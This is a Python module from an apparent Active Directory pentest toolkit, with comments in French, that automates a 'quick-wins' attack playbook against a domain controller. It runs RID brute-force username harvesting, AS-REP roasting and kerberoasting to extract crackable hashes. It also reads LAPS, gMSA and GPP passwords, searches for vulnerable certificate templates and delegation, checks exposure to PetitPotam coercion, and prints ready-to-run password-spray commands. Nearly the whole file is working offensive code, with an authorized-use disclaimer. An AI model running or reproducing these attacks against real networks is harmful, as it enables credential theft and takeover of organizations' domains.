#!/usr/bin/env python3
"""
quickwins - Quick-wins AD à fort ROI.

Réutilise l'infrastructure de adkit (Runner, faketime, helpers creds)
pour rester DRY. Chaque check est volontairement peu coûteux et à forte
probabilité de gain. Les checks "découverte" tournent ; les actions plus
intrusives (spray, exploitation ESC) génèrent des commandes prêtes à copier
SANS les exécuter, sur le même principe que exploit_plan.

Deux familles :
  - SANS creds : AS-REP roast (sur users harvestés), RID brute.
  - AVEC creds : kerberoast, ADCS/ESC, LAPS, gMSA, GPP cpassword, MAQ,
                 delegation, coercion check, + plan de password spray.

USAGE LÉGITIME UNIQUEMENT : cible autorisée (mission, lab, CTF).

Exemples :
  # Sans creds : harvest users + AS-REP
  python3 adkit playbook quickwins 10.10.10.5 -d corp.local

  # Avec creds : toute la batterie
  python3 adkit playbook quickwins dc01.corp.local -d corp.local -u jdoe -p 'pass'

  # Spray : génère le plan (ne spray pas tout seul)
  python3 adkit playbook quickwins 10.10.10.5 -d corp.local -u jdoe -p 'pass' \
          --spray-pass 'Winter2026!'
"""

import argparse
from datetime import datetime
from pathlib import Path

# On réutilise l'infra du script principal.
from ..core import Runner
from ..auth import _faketime_prefix, _creds_to_nxc, _gather_names


# ---------------------------------------------------------------------------
# Helpers spécifiques au playbook
# ---------------------------------------------------------------------------

def _best_dc_fqdn(runner: Runner, target: str, domain: str) -> str:
    """FQDN du DC depuis les sorties déjà collectées, sinon la cible."""
    try:
        names = _gather_names(runner, domain)
    except Exception:
        names = set()
    for n in sorted(names):
        if domain and n.endswith(domain.lower()) and n != domain.lower():
            return n
    return target


def _harvest_users(runner: Runner, target: str) -> Path | None:
    """
    Harvest des users via RID brute (null session). Produit users.txt dans le
    loot. Parse les lignes 'SidTypeUser' pour extraire les sAMAccountName.
    Retourne le chemin du fichier si des users ont été trouvés, sinon None.
    """
    cmd = ["netexec", "smb", target, "-u", "", "-p", "", "--rid-brute"]
    res = runner.run(cmd, name="qw_rid_brute", timeout=300)
    if res.get("status") != "ok":
        return None

    out = Path(res.get("stdout_file", "")) if res.get("stdout_file") else None
    text = res.get("stdout", "")
    users = set()
    for line in text.splitlines():
        if "SidTypeUser" not in line:
            continue
        # Format typique : "...: DOMAIN\\username (SidTypeUser)"
        if "\\" in line:
            after = line.split("\\", 1)[1]
            name = after.split("(")[0].strip()
            if name:
                users.add(name)

    if not users:
        runner._log("QW : aucun user via RID brute (null session fermée ?).")
        return None

    users_file = runner.outdir / "users.txt"
    users_file.write_text("\n".join(sorted(users)) + "\n")
    runner._log(f"QW : {len(users)} users harvestés -> {users_file.name}")
    return users_file


# ---------------------------------------------------------------------------
# Quick-wins SANS credentials
# ---------------------------------------------------------------------------

def qw_asreproast_nocreds(runner: Runner, target: str, creds: dict,
                          domain: str, users_file: Path | None) -> dict:
    """
    AS-REP roasting sans authentification. Nécessite une liste d'users
    (harvestée via RID brute). Sort les hashs crackables hashcat -m 18200.
    """
    if not users_file:
        runner._log("QW asrep(nocreds) : pas de liste d'users -> skip.")
        return {"name": "qw_asrep_nocreds", "status": "no_users"}

    out = runner.outdir / "asrep_nocreds.txt"
    cmd = ["netexec", "ldap", target, "-u", str(users_file), "-p", "",
           "--asreproast", str(out)]
    return runner.run(cmd, name="qw_asrep_nocreds", timeout=400)


# ---------------------------------------------------------------------------
# Quick-wins AVEC credentials (découverte — on exécute, c'est non destructif)
# ---------------------------------------------------------------------------

def _nxc_ldap(target, creds, extra, kerb_sync=False, runner=None):
    cmd = ["netexec", "ldap", target] + _creds_to_nxc(creds) + extra
    if kerb_sync and creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd
    return cmd


def qw_kerberoast(runner, target, creds, domain):
    """Comptes de service kerberoastables (hashcat -m 13100)."""
    out = runner.outdir / "kerberoast_qw.txt"
    cmd = _nxc_ldap(target, creds, ["--kerberoasting", str(out)],
                    kerb_sync=True, runner=runner)
    return runner.run(cmd, name="qw_kerberoast", timeout=400)


def qw_asreproast(runner, target, creds, domain):
    """AS-REP roastables avec creds (plus complet que sans)."""
    out = runner.outdir / "asrep_qw.txt"
    cmd = _nxc_ldap(target, creds, ["--asreproast", str(out)],
                    kerb_sync=True, runner=runner)
    return runner.run(cmd, name="qw_asreproast", timeout=400)


def qw_adcs(runner, target, creds, domain):
    """Détection ADCS via module NXC (repère la présence d'une CA)."""
    cmd = _nxc_ldap(target, creds, ["-M", "adcs"])
    return runner.run(cmd, name="qw_adcs", timeout=300)


def qw_certipy(runner, target, creds, domain):
    """
    Templates de certificats vulnérables (ESC1-ESC8) via certipy.
    Le DC en FQDN aide pour Kerberos ; -dc-ip avec la cible.
    """
    cmd = ["certipy", "find", "-vulnerable", "-stdout"]
    if creds.get("username"):
        cmd += ["-u", f"{creds['username']}@{domain}"]
    if creds.get("password"):
        cmd += ["-p", creds["password"]]
    elif creds.get("hash"):
        cmd += ["-hashes", creds["hash"]]
    if creds.get("kerberos"):
        cmd += ["-k", "-no-pass"]
    cmd += ["-dc-ip", target]
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd
    return runner.run(cmd, name="qw_certipy", timeout=400)


def qw_laps(runner, target, creds, domain):
    """Qui peut lire les mots de passe LAPS (admin local en clair)."""
    cmd = _nxc_ldap(target, creds, ["-M", "laps"])
    return runner.run(cmd, name="qw_laps", timeout=300)


def qw_gmsa(runner, target, creds, domain):
    """Comptes gMSA dont on peut lire le msDS-ManagedPassword."""
    cmd = _nxc_ldap(target, creds, ["--gmsa"], kerb_sync=True, runner=runner)
    return runner.run(cmd, name="qw_gmsa", timeout=300)


def qw_gpp_password(runner, target, creds, domain):
    """GPP cpassword dans SYSVOL (clé AES connue -> déchiffrable)."""
    cmd = ["netexec", "smb", target] + _creds_to_nxc(creds) + \
          ["-M", "gpp_password"]
    return runner.run(cmd, name="qw_gpp_password", timeout=300)


def qw_maq(runner, target, creds, domain):
    """ms-DS-MachineAccountQuota : si > 0, création de compte machine (RBCD)."""
    cmd = _nxc_ldap(target, creds, ["-M", "maq"])
    return runner.run(cmd, name="qw_maq", timeout=200)


def qw_delegation(runner, target, creds, domain):
    """Comptes avec délégation (unconstrained/constrained/RBCD)."""
    cmd = _nxc_ldap(target, creds, ["--find-delegation"])
    return runner.run(cmd, name="qw_delegation", timeout=300)


def qw_coercion_check(runner, target, creds, domain):
    """Check d'exposition PetitPotam (coercion d'auth du DC)."""
    cmd = ["netexec", "smb", target] + _creds_to_nxc(creds) + \
          ["-M", "petitpotam"]
    return runner.run(cmd, name="qw_coercion", timeout=200)


# Découverte avec creds (exécutés, non destructifs).
CREDS_CHECKS = [
    qw_kerberoast, qw_asreproast, qw_adcs, qw_certipy, qw_laps,
    qw_gmsa, qw_gpp_password, qw_maq, qw_delegation, qw_coercion_check,
]


# ---------------------------------------------------------------------------
# Password spray : on GÉNÈRE le plan, on ne spray pas automatiquement.
# Le spray peut verrouiller des comptes -> décision opérateur obligatoire.
# ---------------------------------------------------------------------------

def qw_spray_plan(runner, target, creds, domain, spray_pass,
                  users_file: Path | None) -> dict:
    """
    Génère un plan de password spray sûr : rappelle de vérifier la lockout
    policy AVANT, propose la commande --no-bruteforce --continue-on-success,
    et la validation WinRM des hits. N'exécute rien.
    """
    ufile = users_file or (runner.outdir / "users.txt")
    dc = _best_dc_fqdn(runner, target, domain)

    lines = [
        "=" * 70,
        "  PLAN DE PASSWORD SPRAY (NON exécuté)",
        "  AVANT de lancer : vérifie lockoutThreshold / lockoutObservation.",
        "=" * 70,
        "",
        "1) Récupère/confirme la password policy :",
        f"   $ netexec smb {target} -u <user> -p <pass> --pass-pol",
        "",
        "2) Assure-toi d'avoir une liste d'users :",
        f"   (fichier attendu : {ufile})",
        f"   $ netexec smb {target} -u '' -p '' --rid-brute | "
        f"grep SidTypeUser",
        "",
        "3) Spray UN SEUL mot de passe (jamais plusieurs d'affilée) :",
        f"   $ netexec smb {dc} -u {ufile} -p '{spray_pass}' "
        f"--no-bruteforce --continue-on-success",
        "",
        "4) Valide chaque hit (un [+] sans Pwn3d = creds valides) :",
        f"   $ netexec winrm {dc} -u <hit_user> -p '{spray_pass}' "
        f"-x whoami",
        "",
        "-" * 70,
        "Prudence :",
        " - Garde une marge sous le lockoutThreshold (ex. seuil-2).",
        " - Respecte la fenêtre d'observation entre deux sprays.",
        " - --continue-on-success est incompatible avec l'exécution de commande.",
        " - Le spray par mot de passe (pas par user) limite les verrouillages.",
    ]
    plan = "\n".join(lines)
    plan_path = runner.outdir / "spray_plan.txt"
    plan_path.write_text(plan + "\n")
    runner._log(f"QW spray : plan généré -> {plan_path.name}")
    print("\n" + plan)
    return {"name": "qw_spray_plan", "status": "ok",
            "plan_file": str(plan_path)}


# ---------------------------------------------------------------------------
# Orchestration du playbook
# ---------------------------------------------------------------------------

def main(argv=None):
    p = argparse.ArgumentParser(
        description="Playbook quick-wins AD (réutilise adkit)."
    )
    p.add_argument("target", help="IP ou hostname du DC")
    p.add_argument("-d", "--domain", default="", help="Domaine FQDN")
    p.add_argument("-u", "--username", default="")
    p.add_argument("-p", "--password", default="")
    p.add_argument("-H", "--hash", default="")
    p.add_argument("-k", "--kerberos", action="store_true")
    p.add_argument("-o", "--outdir", default="",
                   help="Dossier loot (défaut: ./quickwins_<target>_<ts>)")
    p.add_argument("--spray-pass", default="",
                   help="Génère un plan de spray pour ce mot de passe")
    p.add_argument("--only", nargs="*", default=None,
                   help="Ne lancer que ces checks (par nom de fonction qw_*)")
    p.add_argument("--skip", nargs="*", default=[])
    args = p.parse_args(argv)

    creds = {"username": args.username, "password": args.password,
             "hash": args.hash, "kerberos": args.kerberos}
    has_creds = bool(args.username and
                     (args.password or args.hash or args.kerberos))

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    outdir = (Path(args.outdir) if args.outdir
              else Path(f"quickwins_{args.target}_{ts}")).resolve()
    runner = Runner(outdir)
    runner._log(f"=== Quick-wins sur {args.target} (domain={args.domain}) ===")

    summary = []

    def selected(name: str) -> bool:
        if args.only and name not in args.only:
            return False
        if name in args.skip:
            return False
        return True

    # --- Phase 1 : sans creds (toujours utile, même si on a des creds) -----
    users_file = None
    if selected("qw_rid_brute"):
        users_file = _harvest_users(runner, args.target)
    else:
        existing = runner.outdir / "users.txt"
        users_file = existing if existing.exists() else None

    if selected("qw_asrep_nocreds"):
        summary.append(qw_asreproast_nocreds(
            runner, args.target, creds, args.domain, users_file))

    # --- Phase 2 : avec creds ----------------------------------------------
    if has_creds and args.domain:
        for func in CREDS_CHECKS:
            if not selected(func.__name__):
                continue
            summary.append(func(runner, args.target, creds, args.domain))
    elif not has_creds:
        runner._log("QW : pas de creds -> phase 2 (checks authentifiés) "
                    "ignorée.")

    # --- Phase 3 : plan de spray (si demandé) ------------------------------
    if args.spray_pass and selected("qw_spray_plan"):
        summary.append(qw_spray_plan(
            runner, args.target, creds, args.domain,
            args.spray_pass, users_file))

    # Récap + highlights (réutilise le moteur de highlights via le Runner).
    runner.report()
    runner._log("=== Quick-wins terminés ===")
    print(f"\n[+] Résultats dans : {outdir}")

